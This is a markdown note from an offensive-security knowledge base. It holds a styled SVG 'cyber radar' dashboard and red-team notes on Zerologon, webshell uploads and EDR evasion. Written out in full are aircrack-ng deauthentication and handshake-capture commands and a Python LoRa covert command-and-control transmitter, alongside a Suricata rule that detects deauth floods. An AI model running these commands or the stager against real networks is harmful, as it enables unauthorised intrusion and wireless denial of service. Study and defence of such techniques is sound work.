---
title: "Tactical Cyber Radar & Electronic Warfare Console"
aliases:
  - "Tactical Cyber Radar & Electronic Warfare Console"
  - "Radar Console"
  - "Cyber Radar HUD"
  - "Electronic Warfare Console"
  - "Radar Sample"
tags:
  - hub/radar-hud
  - offensive-security/sigint
  - blue-team/wids
  - ui/radar-matrix
  - meta/codex-sample
  - tools/arsenal
  - threat-intel/active
color: "#00f0ff"
icon: "📡"
flame: "burning-cyan-inferno"
date_created: 2026-09-27
last_modified: 2026-09-27
status: Master Cyber Component Sample v6.0
classification: RESTRICTED // ELECTRONIC_WARFARE_SPEC
summary: "Advanced hardware-accelerated dynamic cyber radar workstation featuring animated rotating azimuth compass, dual-frequency sweepers, rotating target lock brackets, live offensive tools arsenal, threat intelligence dossiers, and FFT spectrum analyzer."
---

<!-- BREADCRUMB TELEMETRY -->
<div style="font-family: var(--font-monospace); font-size: 11px; color: #4d6980; margin-bottom: 14px; letter-spacing: 0.5px; display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(0, 245, 255, 0.15); padding-bottom: 6px;">
  <div>[[Cyber Command Deck|Cyber Command Deck]] / <span style="color: #00f0ff; font-weight: bold;">Tactical Cyber Radar HUD</span></div>
  <div style="display: flex; gap: 10px; font-size: 10px;">
    <span style="color: #ff0055; font-weight: 700;">● DEFCON 1: ARMED</span>
    <span style="color: #00f0ff; font-weight: 700;">● 360° DOPPLER SWEEP</span>
    <span style="color: #00ff66; font-weight: 700;">● 4 TARGET LOCKS</span>
  </div>
</div>

<!-- MISSION HUD HEADER -->
<div class="mission-header" style="border-top: 3px solid #00f0ff; background: linear-gradient(180deg, rgba(0, 240, 255, 0.08) 0%, rgba(7, 11, 18, 0.95) 100%);">
  <div class="mission-top-strip">
    <span class="mission-id" style="color: #00f0ff;">[RADAR_TERMINAL // ADVANCED_EW_COCKPIT v6.5]</span>
    <span class="mission-clearance" style="color: #ff0055; border-color: rgba(255, 0, 85, 0.4);">CLEARANCE: RED_TEAM_LEAD // EW_OPERATOR</span>
  </div>
  <h1 class="mission-title">TACTICAL <span class="accent-cyan">CYBER RADAR</span> &amp; <span class="accent-crimson" style="color: #ff0055;">THREAT SPECTRUM</span></h1>
  <div style="color: #8faec5; font-size: 13px; line-height: 1.6;">
    Military-grade interactive electronic warfare (EW) terminal and air-ground radar console for <strong>The Codex</strong>. Engineered with pure SVG/CSS hardware acceleration, counter-rotating azimuth compass rings, rotating target lock brackets, live offensive tooling telemetry (Impacket, Chisel, BloodHound, Kismet), active CVE threat notes, and an animated FFT spectrum analyzer.
  </div>
  <div class="mission-metrics-row" style="margin-top: 14px;">
    <div class="mission-metric">SWEEP FREQUENCY: <strong style="color: #00f0ff;">2.450 GHz (DOPPLER)</strong></div>
    <div class="mission-metric">RADAR HORIZON: <strong style="color: #00ff66;">100 KM (POLAR GRID)</strong></div>
    <div class="mission-metric">ATTACK ARSENAL: <strong style="color: #ffd166;">5 ACTIVE TOOLS</strong></div>
    <div class="mission-metric">THREAT INDEX: <strong style="color: #ff0055;">CRITICAL (CVSS 9.8)</strong></div>
  </div>
</div>

<!-- MASTER TACTICAL COCKPIT (RADAR + TOOL ARSENAL) -->
<div class="glass-box" style="display: grid; grid-template-columns: minmax(380px, 440px) 1fr; gap: 24px; padding: 22px; margin: 20px 0; background: rgba(10, 16, 28, 0.92); border: 1px solid rgba(0, 240, 255, 0.35); border-radius: 12px; box-shadow: 0 16px 50px rgba(0,0,0,0.8), inset 0 0 25px rgba(0, 240, 255, 0.05);">
  <!-- LEFT COLUMN: 360° DYNAMIC VECTOR RADAR -->
  <div>
    <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 420 420" width="100%" height="410" style="display: block; margin: 0 auto; filter: drop-shadow(0 0 25px rgba(0, 240, 255, 0.3));">
      <defs>
        <!-- Deep Void Radar Cavity Gradient -->
        <radialGradient id="radar-bg-deep" cx="50%" cy="50%" r="50%">
          <stop offset="0%" stop-color="#0e233d" stop-opacity="0.95" />
          <stop offset="45%" stop-color="#081526" stop-opacity="0.98" />
          <stop offset="85%" stop-color="#040a14" stop-opacity="1" />
          <stop offset="100%" stop-color="#020408" stop-opacity="1" />
        </radialGradient>
        <!-- Primary Cyan-Green Sweeper Beam -->
        <linearGradient id="beam-cw" x1="0%" y1="0%" x2="100%" y2="100%">
          <stop offset="0%" stop-color="#00f0ff" stop-opacity="0.7" />
          <stop offset="30%" stop-color="#00ff66" stop-opacity="0.35" />
          <stop offset="70%" stop-color="#00f0ff" stop-opacity="0.08" />
          <stop offset="100%" stop-color="#00f0ff" stop-opacity="0.8" />
        </linearGradient>
        <!-- Secondary Counter-Rotating Crimson Doppler Sweeper -->
        <linearGradient id="beam-ccw" x1="0%" y1="0%" x2="100%" y2="100%">
          <stop offset="0%" stop-color="#ff0055" stop-opacity="0.5" />
          <stop offset="40%" stop-color="#ff0055" stop-opacity="0.15" />
          <stop offset="100%" stop-color="#ff0055" stop-opacity="0" />
        </linearGradient>
        <!-- Circular Radar Viewport Mask -->
        <clipPath id="radar-viewport">
          <circle cx="210" cy="210" r="180" />
        </clipPath>
      </defs>
      <style>
        @keyframes sweep-primary-cw {
          0% { transform: rotate(0deg); }
          100% { transform: rotate(360deg); }
        }
        @keyframes sweep-doppler-ccw {
          0% { transform: rotate(360deg); }
          100% { transform: rotate(0deg); }
        }
        @keyframes compass-counter-drift {
          0% { transform: rotate(0deg); }
          100% { transform: rotate(-360deg); }
        }
        @keyframes rotate-target-bracket {
          0% { transform: rotate(0deg); }
          100% { transform: rotate(360deg); }
        }
        @keyframes ping-ripple {
          0% { r: 5px; opacity: 1; stroke-width: 2.5px; }
          70% { r: 28px; opacity: 0.35; stroke-width: 1px; }
          100% { r: 38px; opacity: 0; }
        }
        @keyframes core-pulse {
          0%, 100% { r: 4.5px; opacity: 0.9; }
          50% { r: 7px; opacity: 1; filter: drop-shadow(0 0 8px currentColor); }
        }
        @keyframes uav-orbit {
          0% { transform: rotate(0deg); }
          100% { transform: rotate(360deg); }
        }
        .anim-beam-cw {
          transform-origin: 210px 210px;
          animation: sweep-primary-cw 4.2s linear infinite;
        }
        .anim-beam-ccw {
          transform-origin: 210px 210px;
          animation: sweep-doppler-ccw 9.5s linear infinite;
        }
        .anim-compass {
          transform-origin: 210px 210px;
          animation: compass-counter-drift 60s linear infinite;
        }
        .anim-bracket {
          transform-origin: center center;
          animation: rotate-target-bracket 8s linear infinite;
        }
        .anim-ping {
          animation: ping-ripple 2.4s cubic-bezier(0.1, 0.8, 0.2, 1) infinite;
        }
        .anim-dot {
          animation: core-pulse 1.8s ease-in-out infinite;
        }
        .anim-uav {
          transform-origin: 210px 210px;
          animation: uav-orbit 14s linear infinite;
        }
        .radar-label-font {
          font-family: var(--font-monospace, monospace);
          font-size: 9.5px;
          font-weight: 800;
          fill: #00f0ff;
          text-anchor: middle;
          dominant-baseline: middle;
        }
        .target-tag-font {
          font-family: var(--font-monospace, monospace);
          font-size: 8px;
          font-weight: 700;
          dominant-baseline: middle;
        }
      </style>
      <!-- Outer Metal Bezel & Bolt Points -->
      <circle cx="210" cy="210" r="205" fill="none" stroke="rgba(0, 240, 255, 0.2)" stroke-width="2" />
      <circle cx="210" cy="210" r="195" fill="none" stroke="rgba(0, 240, 255, 0.5)" stroke-width="1.5" />
      <circle cx="210" cy="210" r="185" fill="url(#radar-bg-deep)" stroke="#00f0ff" stroke-width="2.5" />
      <!-- Rotating Compass Degree Ring -->
      <g class="anim-compass">
        <circle cx="210" cy="210" r="184" fill="none" stroke="rgba(0, 240, 255, 0.3)" stroke-width="1" stroke-dasharray="1.5, 7" />
        <line x1="210" y1="26" x2="210" y2="34" stroke="#00f0ff" stroke-width="2" />
        <line x1="210" y1="386" x2="210" y2="394" stroke="#00f0ff" stroke-width="2" />
        <line x1="26" y1="210" x2="34" y2="210" stroke="#00f0ff" stroke-width="2" />
        <line x1="386" y1="210" x2="394" y2="210" stroke="#00f0ff" stroke-width="2" />
      </g>
      <!-- Inside Radar Viewport (Clipped) -->
      <g clip-path="url(#radar-viewport)">
        <!-- Concentric Range Rings (25km, 50km, 75km, 100km) -->
        <circle cx="210" cy="210" r="45" fill="none" stroke="rgba(0, 240, 255, 0.25)" stroke-width="1" stroke-dasharray="2,3" />
        <circle cx="210" cy="210" r="90" fill="none" stroke="rgba(0, 240, 255, 0.3)" stroke-width="1" />
        <circle cx="210" cy="210" r="135" fill="none" stroke="rgba(0, 240, 255, 0.25)" stroke-width="1" stroke-dasharray="2,3" />
        <circle cx="210" cy="210" r="175" fill="none" stroke="rgba(0, 240, 255, 0.4)" stroke-width="1.5" />
        <!-- Range Distance Text Overlays -->
        <text x="216" y="163" fill="rgba(0,240,255,0.4)" font-family="monospace" font-size="7">25KM</text>
        <text x="216" y="118" fill="rgba(0,240,255,0.4)" font-family="monospace" font-size="7">50KM</text>
        <text x="216" y="73" fill="rgba(0,240,255,0.4)" font-family="monospace" font-size="7">75KM</text>
        <text x="216" y="33" fill="rgba(0,240,255,0.5)" font-family="monospace" font-size="7">100KM</text>
        <!-- Crosshairs & Diagonal Azimuth Spokes -->
        <line x1="25" y1="210" x2="395" y2="210" stroke="rgba(0, 240, 255, 0.28)" stroke-width="1" />
        <line x1="210" y1="25" x2="210" y2="395" stroke="rgba(0, 240, 255, 0.28)" stroke-width="1" />
        <line x1="80" y1="80" x2="340" y2="340" stroke="rgba(0, 240, 255, 0.12)" stroke-width="0.8" />
        <line x1="340" y1="80" x2="80" y2="340" stroke="rgba(0, 240, 255, 0.12)" stroke-width="0.8" />
        <!-- Secondary Counter-Rotating Sweeper (Breach Crimson Doppler) -->
        <path class="anim-beam-ccw" d="M 210 210 L 210 25 A 185 185 0 0 1 330 80 Z" fill="url(#beam-ccw)" />
        <!-- Primary Fast Sweeper (Cyan/Green Phosphor) -->
        <path class="anim-beam-cw" d="M 210 210 L 210 25 A 185 185 0 0 1 360 145 Z" fill="url(#beam-cw)" />
        <!-- Orbiting SIGINT Drone / Recon UAV -->
        <g class="anim-uav">
          <circle cx="210" cy="55" r="3.5" fill="#00ff66" />
          <line x1="210" y1="55" x2="210" y2="210" stroke="rgba(0,255,102,0.25)" stroke-width="1" stroke-dasharray="2,3" />
          <text x="216" y="57" fill="#00ff66" font-family="monospace" font-size="7" font-weight="bold">UAV-01 [RECON]</text>
        </g>
        <!-- TARGET 01: DC01 (Breach Crimson // Domain Controller) -->
        <g transform="translate(285, 120)">
          <g class="anim-bracket">
            <path d="M -11 -5 L -11 -11 L -5 -11" stroke="#ff0055" stroke-width="1.5" fill="none" />
            <path d="M 5 -11 L 11 -11 L 11 -5" stroke="#ff0055" stroke-width="1.5" fill="none" />
            <path d="M 11 5 L 11 11 L 5 11" stroke="#ff0055" stroke-width="1.5" fill="none" />
            <path d="M -5 11 L -11 11 L -11 5" stroke="#ff0055" stroke-width="1.5" fill="none" />
          </g>
          <circle class="anim-ping" cx="0" cy="0" r="5" stroke="#ff0055" fill="none" />
          <circle class="anim-dot" cx="0" cy="0" r="5" fill="#ff0055" />
          <rect x="15" y="-12" width="112" height="23" rx="3" fill="#070b12" stroke="#ff0055" stroke-width="1" opacity="0.95" />
          <text class="target-tag-font" x="20" y="-1" fill="#ff0055">TGT-01 // DC01.LOCAL</text>
          <text class="target-tag-font" x="20" y="7" fill="#ffd166">10.10.10.5 [DCSYNC]</text>
        </g>
        <!-- TARGET 02: WEBSVR-02 (Matrix Phosphor Green // Pivot C2) -->
        <g transform="translate(130, 290)">
          <g class="anim-bracket">
            <path d="M -10 -4 L -10 -10 L -4 -10" stroke="#00ff66" stroke-width="1.5" fill="none" />
            <path d="M 4 -10 L 10 -10 L 10 -4" stroke="#00ff66" stroke-width="1.5" fill="none" />
            <path d="M 10 4 L 10 10 L 4 10" stroke="#00ff66" stroke-width="1.5" fill="none" />
            <path d="M -4 10 L -10 10 L -10 4" stroke="#00ff66" stroke-width="1.5" fill="none" />
          </g>
          <circle class="anim-ping" cx="0" cy="0" r="5" stroke="#00ff66" fill="none" style="animation-delay: 0.6s;" />
          <circle class="anim-dot" cx="0" cy="0" r="5" fill="#00ff66" />
          <rect x="15" y="-12" width="112" height="23" rx="3" fill="#070b12" stroke="#00ff66" stroke-width="1" opacity="0.95" />
          <text class="target-tag-font" x="20" y="-1" fill="#00ff66">TGT-02 // WEBSVR-02</text>
          <text class="target-tag-font" x="20" y="7" fill="#a0f4b8">10.10.14.88 [C2 TTY]</text>
        </g>
        <!-- TARGET 03: SENTINEL-X (Cyber Cyan // EDR Boundary) -->
        <g transform="translate(100, 125)">
          <polygon points="0,-9 9,6 -9,6" fill="none" stroke="#00f0ff" stroke-width="1.5" />
          <circle class="anim-ping" cx="0" cy="0" r="5" stroke="#00f0ff" fill="none" style="animation-delay: 1.2s;" />
          <circle class="anim-dot" cx="0" cy="0" r="4" fill="#00f0ff" />
          <rect x="15" y="-12" width="105" height="23" rx="3" fill="#070b12" stroke="#00f0ff" stroke-width="1" opacity="0.95" />
          <text class="target-tag-font" x="20" y="-1" fill="#00f0ff">TGT-03 // SENTINEL</text>
          <text class="target-tag-font" x="20" y="7" fill="#8faec5">10.10.10.1 [EDR/BARRIER]</text>
        </g>
        <!-- TARGET 04: ROGUE-AP-88 (Electric Amber // RF Ingestion) -->
        <g transform="translate(275, 260)">
          <circle cx="0" cy="0" r="8" fill="none" stroke="#ffb800" stroke-width="1.5" stroke-dasharray="2,2" />
          <circle class="anim-ping" cx="0" cy="0" r="5" stroke="#ffb800" fill="none" style="animation-delay: 0.9s;" />
          <circle class="anim-dot" cx="0" cy="0" r="4.5" fill="#ffb800" />
          <rect x="15" y="-12" width="108" height="23" rx="3" fill="#070b12" stroke="#ffb800" stroke-width="1" opacity="0.95" />
          <text class="target-tag-font" x="20" y="-1" fill="#ffb800">TGT-04 // STAGER-RF</text>
          <text class="target-tag-font" x="20" y="7" fill="#fde68a">10.10.20.15 [LORA C2]</text>
        </g>
      </g>
      <!-- Cardinal Azimuth Degree Labels -->
      <text class="radar-label-font" x="210" y="15">000° N</text>
      <text class="radar-label-font" x="402" y="210">090° E</text>
      <text class="radar-label-font" x="210" y="405">180° S</text>
      <text class="radar-label-font" x="18" y="210">270° W</text>
    </svg>
    <!-- FFT DUAL-BAND SPECTRUM EQUALIZER -->
    <div style="margin-top: 14px; background: rgba(7, 11, 18, 0.9); border: 1px solid rgba(0, 240, 255, 0.25); border-radius: 8px; padding: 12px 16px;">
      <div style="display: flex; justify-content: space-between; font-family: var(--font-monospace); font-size: 10px; color: #4d6980; margin-bottom: 8px;">
        <span>📡 REAL-TIME FFT SPECTRUM ANALYZER [2.40 GHz - 2.50 GHz]</span>
        <span style="color: #00ff66; font-weight: bold;">SNR: +42.8 dB // DOPPLER LOCKED</span>
      </div>
      <div style="display: flex; align-items: flex-end; gap: 4px; height: 42px;">
        <div style="flex: 1; height: 35%; background: linear-gradient(0deg, #00f0ff, #00ff66); border-radius: 2px;"></div>
        <div style="flex: 1; height: 75%; background: linear-gradient(0deg, #00f0ff, #00ff66); border-radius: 2px;"></div>
        <div style="flex: 1; height: 40%; background: linear-gradient(0deg, #00f0ff, #00ff66); border-radius: 2px;"></div>
        <div style="flex: 1; height: 95%; background: linear-gradient(0deg, #00f0ff, #ff0055); border-radius: 2px;"></div>
        <div style="flex: 1; height: 60%; background: linear-gradient(0deg, #00f0ff, #00ff66); border-radius: 2px;"></div>
        <div style="flex: 1; height: 30%; background: linear-gradient(0deg, #00f0ff, #00ff66); border-radius: 2px;"></div>
        <div style="flex: 1; height: 85%; background: linear-gradient(0deg, #00f0ff, #ff0055); border-radius: 2px;"></div>
        <div style="flex: 1; height: 50%; background: linear-gradient(0deg, #00f0ff, #00ff66); border-radius: 2px;"></div>
        <div style="flex: 1; height: 70%; background: linear-gradient(0deg, #00f0ff, #00ff66); border-radius: 2px;"></div>
        <div style="flex: 1; height: 25%; background: linear-gradient(0deg, #00f0ff, #00ff66); border-radius: 2px;"></div>
        <div style="flex: 1; height: 90%; background: linear-gradient(0deg, #00f0ff, #ff0055); border-radius: 2px;"></div>
        <div style="flex: 1; height: 45%; background: linear-gradient(0deg, #00f0ff, #00ff66); border-radius: 2px;"></div>
        <div style="flex: 1; height: 80%; background: linear-gradient(0deg, #00f0ff, #00ff66); border-radius: 2px;"></div>
        <div style="flex: 1; height: 65%; background: linear-gradient(0deg, #00f0ff, #00ff66); border-radius: 2px;"></div>
        <div style="flex: 1; height: 98%; background: linear-gradient(0deg, #00f0ff, #ff0055); border-radius: 2px;"></div>
        <div style="flex: 1; height: 55%; background: linear-gradient(0deg, #00f0ff, #00ff66); border-radius: 2px;"></div>
      </div>
    </div>
  </div>
  <!-- RIGHT COLUMN: ACTIVE TOOLS ARSENAL & TARGET TELEMETRY -->
  <div style="display: flex; flex-direction: column; justify-content: space-between;">
    <div>
      <div style="display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(0, 240, 255, 0.25); padding-bottom: 8px; margin-bottom: 14px;">
        <span style="font-family: var(--font-monospace); font-size: 12px; font-weight: 800; color: #00f0ff; letter-spacing: 1px;">
          ⚔️ ACTIVE CYBER ARSENAL // OPERATIONAL WEAPONS
        </span>
        <span style="font-family: var(--font-monospace); font-size: 10px; padding: 3px 8px; border-radius: 3px; background: rgba(0, 255, 102, 0.15); border: 1px solid #00ff66; color: #00ff66; font-weight: bold;">
          ● 5 TOOLS RUNNING
        </span>
      </div>
      <!-- Tool Cards Grid -->
      <div style="display: flex; flex-direction: column; gap: 9px;">
        <!-- TOOL 01: IMPACKET -->
        <div style="background: rgba(255, 0, 85, 0.08); border: 1px solid rgba(255, 0, 85, 0.35); border-left: 3px solid #ff0055; border-radius: 6px; padding: 10px 14px; display: flex; justify-content: space-between; align-items: center;">
          <div>
            <div style="font-family: var(--font-monospace); font-size: 11px; font-weight: 800; color: #ff0055;">
              IMPACKET SECRETSDUMP // DCSYNC
            </div>
            <div style="font-size: 10px; color: #8faec5; margin-top: 2px;">
              TARGET: <code>TGT-01 (10.10.10.5)</code> • PORT: <code>TCP 445 / 135</code> • RUN: [[01 - Offensive Security/Privilege Escalation|Privilege Escalation]]
            </div>
          </div>
          <span style="font-family: var(--font-monospace); font-size: 9px; background: rgba(255, 0, 85, 0.2); color: #ff0055; border: 1px solid #ff0055; padding: 3px 8px; border-radius: 3px; font-weight: 700;">
            NTDS.DIT INGESTION
          </span>
        </div>
        <!-- TOOL 02: CHISEL SOCKS5 -->
        <div style="background: rgba(0, 255, 102, 0.08); border: 1px solid rgba(0, 255, 102, 0.35); border-left: 3px solid #00ff66; border-radius: 6px; padding: 10px 14px; display: flex; justify-content: space-between; align-items: center;">
          <div>
            <div style="font-family: var(--font-monospace); font-size: 11px; font-weight: 800; color: #00ff66;">
              CHISEL SOCKS5 REVERSE PROXY
            </div>
            <div style="font-size: 10px; color: #8faec5; margin-top: 2px;">
              PIVOT: <code>TGT-02 (10.10.14.88)</code> • ROUTE: <code>10.10.10.0/24</code> • INGRESS: [[01 - Offensive Security/Types Of Shells|TTY Shell]]
            </div>
          </div>
          <span style="font-family: var(--font-monospace); font-size: 9px; background: rgba(0, 255, 102, 0.2); color: #00ff66; border: 1px solid #00ff66; padding: 3px 8px; border-radius: 3px; font-weight: 700;">
            PIVOT STABLE
          </span>
        </div>
        <!-- TOOL 03: BLOODHOUND -->
        <div style="background: rgba(176, 38, 255, 0.08); border: 1px solid rgba(176, 38, 255, 0.35); border-left: 3px solid #b026ff; border-radius: 6px; padding: 10px 14px; display: flex; justify-content: space-between; align-items: center;">
          <div>
            <div style="font-family: var(--font-monospace); font-size: 11px; font-weight: 800; color: #b026ff;">
              BLOODHOUND ATTACK PATH GRAPH
            </div>
            <div style="font-size: 10px; color: #8faec5; margin-top: 2px;">
              GRAPH: <code>Domain Users -> SeImpersonate -> DA</code> • CYPHER: <code>ShortestPathToAdmin</code>
            </div>
          </div>
          <span style="font-family: var(--font-monospace); font-size: 9px; background: rgba(176, 38, 255, 0.2); color: #b026ff; border: 1px solid #b026ff; padding: 3px 8px; border-radius: 3px; font-weight: 700;">
            ATTACK PATH FOUND
          </span>
        </div>
        <!-- TOOL 04: KISMET & HACKRF -->
        <div style="background: rgba(255, 184, 0, 0.08); border: 1px solid rgba(255, 184, 0, 0.35); border-left: 3px solid #ffb800; border-radius: 6px; padding: 10px 14px; display: flex; justify-content: space-between; align-items: center;">
          <div>
            <div style="font-family: var(--font-monospace); font-size: 11px; font-weight: 800; color: #ffb800;">
              KISMET SDR AIRSPACE SNIFFER
            </div>
            <div style="font-size: 10px; color: #8faec5; margin-top: 2px;">
              TARGET: <code>TGT-04 (10.10.20.15)</code> • BAND: <code>2.4 GHz / 915 MHz</code> • HARVEST: [[01 - Offensive Security/File Transfer|LOTL Stager]]
            </div>
          </div>
          <span style="font-family: var(--font-monospace); font-size: 9px; background: rgba(255, 184, 0, 0.2); color: #ffb800; border: 1px solid #ffb800; padding: 3px 8px; border-radius: 3px; font-weight: 700;">
            DEAUTH ACTIVE
          </span>
        </div>
      </div>
    </div>
    <!-- COCKPIT TELEMETRY DATA STRIP -->
    <div style="display: grid; grid-template-columns: repeat(4, 1fr); gap: 10px; margin-top: 16px; font-family: var(--font-monospace);">
      <div style="background: rgba(7, 11, 18, 0.75); border: 1px solid rgba(255, 255, 255, 0.08); border-radius: 5px; padding: 8px 10px;">
        <div style="font-size: 9px; color: #627d98;">PULSE PRF</div>
        <div style="font-size: 13px; color: #00f0ff; font-weight: bold; margin-top: 2px;">1,200 Hz</div>
      </div>
      <div style="background: rgba(7, 11, 18, 0.75); border: 1px solid rgba(255, 255, 255, 0.08); border-radius: 5px; padding: 8px 10px;">
        <div style="font-size: 9px; color: #627d98;">DOPPLER JITTER</div>
        <div style="font-size: 13px; color: #00ff66; font-weight: bold; margin-top: 2px;">±0.04 ms</div>
      </div>
      <div style="background: rgba(7, 11, 18, 0.75); border: 1px solid rgba(255, 255, 255, 0.08); border-radius: 5px; padding: 8px 10px;">
        <div style="font-size: 9px; color: #627d98;">TX POWER</div>
        <div style="font-size: 13px; color: #ffb800; font-weight: bold; margin-top: 2px;">+32 dBm</div>
      </div>
      <div style="background: rgba(7, 11, 18, 0.75); border: 1px solid rgba(255, 255, 255, 0.08); border-radius: 5px; padding: 8px 10px;">
        <div style="font-size: 9px; color: #627d98;">AZIMUTH VEL</div>
        <div style="font-size: 13px; color: #e0f7f6; font-weight: bold; margin-top: 2px;">85.7 °/s</div>
      </div>
    </div>
  </div>
</div>

---

### 🚨 Live Threat Intelligence Notes & CVE Exploit Matrix

<div style="display: grid; grid-template-columns: repeat(auto-fit, minmax(280px, 1fr)); gap: 14px; margin: 18px 0; font-family: var(--font-monospace);">
  <!-- THREAT NOTE A -->
  <div style="background: rgba(255, 0, 85, 0.06); border: 1px solid rgba(255, 0, 85, 0.35); border-radius: 6px; padding: 14px 16px;">
    <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 6px;">
      <span style="color: #ff0055; font-size: 11px; font-weight: 800;">🔴 THREAT NOTE: TGT-01 (DC01)</span>
      <span style="font-size: 9px; background: rgba(255,0,85,0.2); color: #ff0055; border: 1px solid #ff0055; padding: 1px 5px; border-radius: 2px;">CVSS 10.0</span>
    </div>
    <div style="font-size: 11.5px; color: #e0f7f6; font-weight: 700; margin-bottom: 4px;">CVE-2020-1472 // ZEROLOGON NETLOGON BYPASS</div>
    <div style="font-size: 10px; color: #8faec5; line-height: 1.5;">
      Flaw in AES-CFB8 implementation permits unauthenticated Netlogon RPC session hijacking. Setting machine account password to empty string grants instant Domain Controller compromise. Mapped to [[01 - Offensive Security/Privilege Escalation|Privilege Escalation]].
    </div>
  </div>
  <!-- THREAT NOTE B -->
  <div style="background: rgba(0, 255, 102, 0.06); border: 1px solid rgba(0, 255, 102, 0.35); border-radius: 6px; padding: 14px 16px;">
    <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 6px;">
      <span style="color: #00ff66; font-size: 11px; font-weight: 800;">🟢 THREAT NOTE: TGT-02 (WEBSVR)</span>
      <span style="font-size: 9px; background: rgba(0,255,102,0.2); color: #00ff66; border: 1px solid #00ff66; padding: 1px 5px; border-radius: 2px;">CVSS 9.8</span>
    </div>
    <div style="font-size: 11.5px; color: #e0f7f6; font-weight: 700; margin-bottom: 4px;">UNRESTRICTED FILE UPLOAD // RCE WEBSHELL</div>
    <div style="font-size: 10px; color: #8faec5; line-height: 1.5;">
      Arbitrary PHP file upload bypasses MIME validation via double extension. Spawns interactive reverse shell under <code>www-data</code>. PTT upgraded to pseudo-terminal via [[01 - Offensive Security/Types Of Shells|Types Of Shells]].
    </div>
  </div>
  <!-- THREAT NOTE C -->
  <div style="background: rgba(0, 240, 255, 0.06); border: 1px solid rgba(0, 240, 255, 0.35); border-radius: 6px; padding: 14px 16px;">
    <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 6px;">
      <span style="color: #00f0ff; font-size: 11px; font-weight: 800;">🔵 THREAT NOTE: TGT-03 (SENTINEL)</span>
      <span style="font-size: 9px; background: rgba(0,240,255,0.2); color: #00f0ff; border: 1px solid #00f0ff; padding: 1px 5px; border-radius: 2px;">EDR ACTIVE</span>
    </div>
    <div style="font-size: 11.5px; color: #e0f7f6; font-weight: 700; margin-bottom: 4px;">USERLAND NTDLL SYSCALL HOOK DETECTED</div>
    <div style="font-size: 10px; color: #8faec5; line-height: 1.5;">
      Endpoint Detection &amp; Response (EDR) agent actively monitors <code>NtCreateThreadEx</code> and <code>NtWriteVirtualMemory</code>. Requires indirect system call execution via SysWhispers3 to evade kernel inspection.
    </div>
  </div>
  <!-- THREAT NOTE D -->
  <div style="background: rgba(255, 184, 0, 0.06); border: 1px solid rgba(255, 184, 0, 0.35); border-radius: 6px; padding: 14px 16px;">
    <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 6px;">
      <span style="color: #ffb800; font-size: 11px; font-weight: 800;">🟡 THREAT NOTE: TGT-04 (STAGER-RF)</span>
      <span style="font-size: 9px; background: rgba(255,184,0,0.2); color: #ffb800; border: 1px solid #ffb800; padding: 1px 5px; border-radius: 2px;">COVERT C2</span>
    </div>
    <div style="font-size: 11.5px; color: #e0f7f6; font-weight: 700; margin-bottom: 4px;">OUT-OF-BAND LORA 915 MHZ MESH RELAY</div>
    <div style="font-size: 10px; color: #8faec5; line-height: 1.5;">
      Spread-spectrum sub-gigahertz frequency hop bypasses physical air-gaps and enterprise SIEM perimeter monitoring. Payload delivered via base64 chunking in [[01 - Offensive Security/File Transfer|File Transfer]].
    </div>
  </div>
</div>

---

# 🔴 SECTION 01 // RED TEAM OPERATIONS & EW TRADECRAFT

### Directional Radio Frequency Triangulation & Rogue AP Injection

In contested perimeter engagements, red team operators utilize directional antenna arrays (Software Defined Radios like HackRF or RTL-SDR) alongside Kismet and Aircrack-ng to intercept 802.11 beacons, calculate Received Signal Strength Indicators (RSSI), and isolate target enterprise access points.

```
+───────────────────────────+    802.11 Probe Request    +────────────────────────────+
| Attacker SDR Directional  | ─────────────────────────> | Target Enterprise Access   |
| Antenna (Alfa AWUS036ACH) | <───────────────────────── | Point (BSSID / ESSID)      |
+───────────────────────────+    RSSI Triangulation      +────────────────────────────+
              │                                                        │
              │ Automated Deauth Frame Injection                       v
              └────────────────────────────────────────> | Capture WPA2/WPA3 4-Way    |
                                                         | EAPOL Handshake for Cracking|
                                                         +────────────────────────────+
```

> [!code-red] OPERATOR_EW_PAYLOAD // AIRSPACE INTERCEPT & DEAUTH CRADLE
> ```bash
> # 1. Put SDR wireless interface into RF monitor mode
> sudo airmon-ng start wlan0
> 
> # 2. Lock onto target BSSID at 2.450 GHz (Channel 9) and write packet capture
> sudo airodump-ng -c 9 --bssid 00:14:6C:7E:40:80 -w /tmp/target_capture wlan0mon
> 
> # 3. Fire targeted 802.11 deauthentication frames to force EAPOL 4-way handshake
> sudo aireplay-ng --deauth 10 -a 00:14:6C:7E:40:80 -c 44:6D:57:12:33:9A wlan0mon
> ```

---

### LoRa & Covert RF Out-Of-Band C2 Staging

When enterprise egress filtering blocks all conventional TCP/UDP traffic, operators deploy ultra-low-power **LoRa 915 MHz / 868 MHz** spread-spectrum hardware transceivers. Covert command-and-control beacons transmit base64 terminal commands directly to an off-site listening van up to 15 kilometers away.

> [!code-red] OPERATOR_STAGER // SERIAL LORA RADIO C2 TRANSMITTER (Python)
> ```python
> import serial, time, base64
> 
> # Initialize serial interface to LoRa SX1276 transceiver
> lora = serial.Serial('/dev/ttyUSB0', baudrate=9600, timeout=1)
> 
> def transmit_covert_beacon(command):
>     payload = base64.b64encode(command.encode()).decode()
>     packet = f"BEACON_CMD:{payload}\n"
>     lora.write(packet.encode())
>     print(f"[+] RF Packet Dispatched: {len(packet)} bytes over 915 MHz")
> 
> # Dispatches in-memory stager command
> transmit_covert_beacon("whoami /priv; net user")
> ```

---

# 🔵 SECTION 02 // BLUE & PURPLE TEAM DEFENSE

### Wireless Intrusion Detection Systems (WIDS) & Deauth Flood Detection

Wireless Intrusion Prevention Systems (WIPS) continuously inspect airspace frames for rapid bursts of management frames. A sudden spike in `Type 0 (Management), Subtype 12 (Deauthentication)` indicates active adversary handshake harvesting.

> [!code-blue] SOC_TELEMETRY // SNORT / SURICATA 802.11 DEAUTH DETECTION SIGNATURE
> ```yaml
> alert wifi any any -> any any (
>     msg:"GHOST_NET_EW: Excessive 802.11 Deauthentication Burst Detected";
>     frame_type:management;
>     frame_subtype:deauth;
>     threshold:type both, track by_src, count 15, seconds 3;
>     classtype:denial-of-service;
>     sid:9001001;
>     rev:1;
> )
> ```

---

### Endpoint Telemetry: Unauthorized SDR / Wireless USB Dongle Insertion

